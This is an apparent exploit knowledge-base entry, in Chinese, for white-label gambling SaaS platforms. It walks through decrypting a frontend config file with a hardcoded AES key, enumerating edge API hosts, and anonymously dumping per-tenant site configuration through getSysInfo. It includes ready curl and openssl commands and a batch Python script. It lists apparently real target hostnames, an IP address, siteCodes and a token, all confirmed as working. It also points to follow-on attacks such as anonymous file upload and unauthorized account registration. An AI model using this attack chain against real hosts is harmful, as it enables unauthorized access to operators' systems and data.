# 白标博彩 SaaS api_domain 边缘主机零凭据 getSysInfo（明文全量站点配置）
# 入口：https://<api_domain>/hall/api/gohal/getSysInfo
# 链路：/cocos/config_data.json（AES-128-ECB，key="thanks,pig4cloud"）→ api_domain[] → 该边缘主机匿名明文配置
# 等级：medium（未授权读站点级配置；不直接给登录态）

## 1. 前置条件
- 目标有一个白标大厅（www./vip./9./h5. 子域，或裸 IP 边缘节点）暴露 /cocos/config_data.json。
- 本机可执行 curl / openssl / python3；有系统代理时一律 --noproxy '*'。
- 零账号、零 Cookie、零 token。

## 2. 原理
config_data.json 是前端启动配置，用硬编码 AES-128-ECB（key 为 ASCII "thanks,pig4cloud"，
hex 7468616e6b732c70696734636c6f7564）加密，解出来包含 api_domain[]（该租户的一批边缘 API 主机）
与 siteCode。这些 api_domain 主机是「面向玩家 App/H5 的明文 API 边缘」，与大厅网关（AES json_cipher
信封 + static token + Host 站点门）是两条不同的入口：它只按请求头 siteCode/currency 选租户，
不做任何身份校验，直接把 131~136 键的站点配置以明文 JSON 返回。

## 3. 复现步骤

### 3.0 判定目标是否同栈
    curl -sk --noproxy '*' -D - -o /dev/null https://<lobby>/cocos/config_data.json
判据：200 + content-type: application/json，body 是纯 base64（首字节不是 '{'）。

### 3.1 解密取 api_domain / siteCode
    curl -sk --noproxy '*' -o cd.json https://<lobby-or-edge-ip>/cocos/config_data.json
    base64 -d cd.json | openssl enc -d -aes-128-ecb -K 7468616e6b732c70696734636c6f7564
示例输出（字段裁剪）：
    {"siteBucketSwitchStatus":1,
     "api_domain":["https://<rand1>.ft9b7z.top","https://<rand2>.5tie97.top", ... 8 条],
     "combo_domain":[...], "siteCode":"3557", ...}
- 每台 api_domain 的站点身份由 siteCode 决定；一台主机常只服务它绑定的租户。
- 若返回明文 '{' 开头，直接当 JSON 用（少数站点未加密）。

### 3.2 对每台 api_domain 请求 getSysInfo（只带 3 个头）
    curl -sk --noproxy '*' "https://<api_domain>/hall/api/gohal/getSysInfo?currency=CNY&language=en&platformType=5&osType=0" \
         -H 'siteCode: <siteCode>' -H 'currency: CNY' -H 'x-data-mode: 1'
命中响应（实测裁剪）：
    HTTP/1.1 200  ~8.1-10.1KB  application/json
    {"code":1,"msg":"返回成功","time":1794461747,
     "data":{"token":"b2e3d672-9d88-47a7-81b4-9d7ffc62054f",
             "registermode":3,"site_status":0,
             "free_training_switch":1,
             "forget_account_passwd_phone_verify_switch":1,
             "forget_bank_passwd_phone_verify_switch":1,
             "forget_bank_passwd_question_verify_switch":1,
             "forget_account_passwd_question_verify_switch":1,
             "serverversion":"v1.0.0.1","resversion":"v1.0.0.1",
             "recommendAreaCode":"+65", ... }}
说明：data.token 是前端公开静态 token（全站访客共用），不是会话凭据，不能直接登录后台；
它的价值是给后续 bffApi / 注册 / 上传等接口当公共头用。

### 3.3 批量脚本
```python
#!/usr/bin/env python3
# api_domain_getsysinfo_anon.py  host:siteCode [host:siteCode ...]
import base64, json, subprocess, sys

AES_KEY_HEX = "7468616e6b732c70696734636c6f7564"   # ascii "thanks,pig4cloud"

def curl(url, *extra, timeout=20):
    return subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", str(timeout),
                           "-w", "\n%{http_code}", url, *extra],
                          capture_output=True, text=True).stdout

def get_config(lobby):
    out = subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", "20",
                          f"https://{lobby}/cocos/config_data.json"],
                         capture_output=True).stdout
    if out.lstrip()[:1] == b"{":
        return json.loads(out)
    plain = subprocess.run(["openssl", "enc", "-d", "-aes-128-ecb", "-K", AES_KEY_HEX],
                           input=base64.b64decode(out), capture_output=True).stdout
    return json.loads(plain)

def get_sysinfo(host, site_code, currency="CNY"):
    url = (f"https://{host}/hall/api/gohal/getSysInfo"
           f"?currency={currency}&language=en&platformType=5&osType=0")
    raw = curl(url, "-H", f"siteCode: {site_code}", "-H", f"currency: {currency}",
               "-H", "x-data-mode: 1")
    body, code = raw.rsplit("\n", 1)
    try:
        return code, json.loads(body)
    except Exception:
        return code, {"_raw": body[:200]}

def main():
    for spec in sys.argv[1:]:
        host, _, sc = spec.partition(":")
        http, j = get_sysinfo(host, sc)
        d = j.get("data") or {}
        print(f"[{http}] {host} siteCode={sc} code={j.get('code')} keys={len(d)} "
              f"registermode={d.get('registermode')} site_status={d.get('site_status')} "
              f"recommendAreaCode={d.get('recommendAreaCode')}")
        if j.get("code") == 1:
            with open(f"sysinfo_{sc}.json", "w") as f:
                json.dump(j, f, ensure_ascii=False, indent=1)

if __name__ == "__main__":
    main()
```
用法：
    python3 api_domain_getsysinfo_anon.py \
      3g5we6aw5f2g6e3rwq.ft9b7z.top:3557 \
      jdgj-9191-casfegsr.datangjiu.net:526 \
      a0054yap.pay4500.com:1111 \
      k8h5g64gf74.nexinfrax.com:2778 \
      101.237.36.57:3086

## 4. 判据与负控
- 成功：HTTP 200；body 明文 JSON，code=1，msg=返回成功；data 键数 131~136；
  data 含 token / registermode / site_status / recommendAreaCode / 各类 verify switch。
  不同租户键数不同（131/132/133/136 都出现过），键数差异本身就是「这是真租户数据」的证据。
- 负控必须做：
  · 去掉 siteCode 头 → 200 但 body 约 125B 的空错误体；
  · siteCode=99999 → 200 {"code":0,"err_code":41000,"msg":"Failed to obtain server, please try again(error: <hex>)"}。
  两者都不返回 data ⇒ 说明 data 是按 siteCode 取的真租户配置，不是通用模板。
- 实测主机→siteCode 对照（5/5 通）：
  | api_domain | siteCode | 键数 |
  |---|---|---|
  | 3g5we6aw5f2g6e3rwq.ft9b7z.top | 3557 | 133 |
  | jdgj-9191-casfegsr.datangjiu.net | 526 | 133 |
  | a0054yap.pay4500.com | 1111 | 136 |
  | k8h5g64gf74.nexinfrax.com | 2778 | 131 |
  | 101.237.36.57 | 3086 | 132 |

## 5. 失败时的常见原因
- 返回 {"encryptString":"..."}：打到了大厅网关（/hall 的密文面），不是 api_domain。换成 config_data.json 里
  api_domain[] 的主机；这是两条入口，混用必错。
- code=0 / err_code=41000「Failed to obtain server」：siteCode 写错，或该主机不绑定这个租户（边缘按站点分区）。
- HTTP 401/403 或 data 为空：该主机已收紧鉴权，本条在该主机上作废，换同族主机或回到 Host 绕过面。
- body 极短（~125B）：漏了 siteCode 头。
- currency 报错：换该站真实启用币种（CNY/USDT/PKR/THB 各站不同，从 config_data.json 或页面默认值取）。
- 本机有系统代理：不 --noproxy 会把代理页的 200 当命中。
- 只看到 200 就下结论：必须看 body 的 code 与 data 键数，并做负控。

## 6. 同族关联 / 后续面
- 解 config_data.json 的通用方法（多域族、多密钥变体）：kb#1323
- 大厅网关 AES json_cipher + Host: localhost 跨租户（不同利用点）：kb#1331
- BFF 聚合层匿名代发内部路由：kb#1327
- 匿名上传写 OSS：kb#1333 / kb#1340
- 无码注册建号：kb#1343
拿到本条的 registermode / register_validate_mode / enable_using_sms / 风控开关后，再决定走哪条后续链。